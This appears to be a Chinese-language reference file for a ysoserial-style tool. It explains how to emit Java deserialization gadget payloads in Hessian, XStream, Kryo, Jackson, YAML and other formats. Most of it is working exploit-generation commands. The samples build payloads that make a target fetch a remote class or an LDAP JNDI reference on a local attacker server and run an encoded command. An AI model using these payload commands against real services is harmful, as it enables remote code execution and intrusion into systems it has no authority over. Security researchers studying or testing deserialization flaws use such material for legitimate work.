# 多格式输出

## 何时读这个文件

- 目标 sink 不是标准 Java 原生反序列化
- 需要 Hessian / XStream / Kryo / Jackson / YAML / Castor / JsonIO 等格式

## 开关

- `-he1`：Hessian1
- `-he2`：Hessian2
- `-xs`：XStream
- `-kryo`：Kryo
- `-jy`：JYaml
- `-js`：JsonIO
- `-yb`：YamlBeans
- `-ca`：Castor
- `-jk`：Jackson

## 常见 `-p` 类型

- 命令：如 `/usr/bin/gedit`
- 远程 class URL：如 `http://127.0.0.1:8080/ExecObject`
- JNDI URL：如 `ldap://127.0.0.1:1389/Deserialization/...`

## 样例

```bash
java -jar ysoserial-<version>.jar -y -g Resin -p http://127.0.0.1:8080/ExecObject -he1
java -jar ysoserial-<version>.jar -y -g Resin -p http://127.0.0.1:8080/ExecObject -he2
java -jar ysoserial-<version>.jar -y -g ImageIO -p /usr/bin/gedit -xs
java -jar ysoserial-<version>.jar -y -g SpringAbstractBeanFactoryPointcutAdvisor -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -kryo
java -jar ysoserial-<version>.jar -y -g JdbcRowSet -p ldap://127.0.0.1:1389/Deserialization/CommonsCollections5/command/Base64/b3BlbiAv -jk
```

## Kryo 备注

wiki 点名支持：`Rome`、`SpringPartiallyComparableAdvisorHolder`、`Groovy`、`Resin`、`LazySearchEnumeration`、`BindingEnumeration`、`ServiceLoader`、`ImageIO`、`XBean`。

遇到额外 gadget 时先查源码，不要直接假设可用。
